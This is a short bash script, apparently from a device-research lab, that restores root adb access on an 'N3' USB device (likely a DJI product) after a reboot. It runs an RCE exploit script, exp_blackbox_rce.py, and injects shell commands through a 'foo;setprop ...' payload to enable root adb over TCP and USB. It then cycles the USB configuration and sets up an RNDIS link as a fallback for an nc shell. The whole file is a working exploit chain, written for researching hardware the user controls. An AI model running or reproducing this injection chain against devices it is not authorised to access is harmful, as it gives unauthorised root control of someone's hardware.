#!/bin/bash
# n3_reentry.sh — re-establish adb root on the N3 after a reboot.
# Runs either on the lab host (ssh to Pi) or directly on the Pi.
#
# The target host is not hardcoded; provide it via the environment:
#   SSH_PI  — full override, used verbatim as the remote-run prefix
#             (e.g. "ssh -o BatchMode=yes root@<pi-host>"); skips probing.
#   PI_HOST — hostname/IP of the Pi; probed with a short ssh and, if
#             reachable, used as "ssh ... root@$PI_HOST". If the probe
#             fails, the script runs locally (PI="").
# Exits with an error if neither variable is set.
set -u
if [ -n "${SSH_PI:-}" ]; then
  PI="$SSH_PI"
elif [ -n "${PI_HOST:-}" ]; then
  if ssh -o BatchMode=yes -o ConnectTimeout=3 "root@$PI_HOST" true 2>/dev/null; then
    PI="ssh -o BatchMode=yes -o ConnectTimeout=5 root@$PI_HOST"
  else
    PI=""
  fi
else
  echo "n3_reentry.sh: ERROR: no target host set — export SSH_PI (full ssh prefix override) or PI_HOST (Pi hostname/IP)" >&2
  exit 1
fi
DUML=/tmp/duml_tool

run() {
  local cmd="$1"
  if [ -n "$PI" ]; then
    $PI "$cmd"
  else
    eval "$cmd"
  fi
}

echo "=== 1. wait for USB device ==="
for i in $(seq 1 30); do
  if run 'lsusb | grep -q 2ca3:0020' 2>/dev/null; then echo "device present"; break; fi
  sleep 2
done

echo "=== 2. RCE probe (handler alive?) ==="
run "cd $DUML && timeout 60 python3 exp_blackbox_rce.py --probe --send --yes 2>&1 | tail -2"

echo "=== 3. setprop injection (adb root + tcp + usb config with adb) ==="
run "cd $DUML && timeout 60 python3 exp_blackbox_rce.py --cmd 'foo;setprop service.adb.root 1;setprop service.adb.tcp.port 5555;setprop sys.usb.config rndis,mass_storage,bulk,acm,adb' --send --yes 2>&1 | tail -2"

echo "=== 4. USB config cycle (forces re-enumeration with adb function) ==="
run "cd $DUML && timeout 30 python3 exp_blackbox_rce.py --cmd 'foo;(setprop sys.usb.config none; sleep 3; setprop sys.usb.config rndis,mass_storage,bulk,acm,adb) > /data/local/tmp/usbcycle.log 2>&1 &' --send --yes 2>&1 | tail -1"
echo "(transport error on reply is expected — the bulk pipe drops during the cycle)"
sleep 12

echo "=== 5. adb check ==="
run 'adb devices 2>&1'
run 'adb root 2>&1; sleep 2; adb shell id 2>&1'

echo "=== 6. RNDIS address (for nc shell fallback) ==="
run 'ip addr add 192.168.60.1/24 dev enx3a2d05735b35 2>/dev/null; ip link set enx3a2d05735b35 up 2>/dev/null; ping -c1 -W2 192.168.60.2 2>&1 | tail -1'

echo "=== DONE ==="
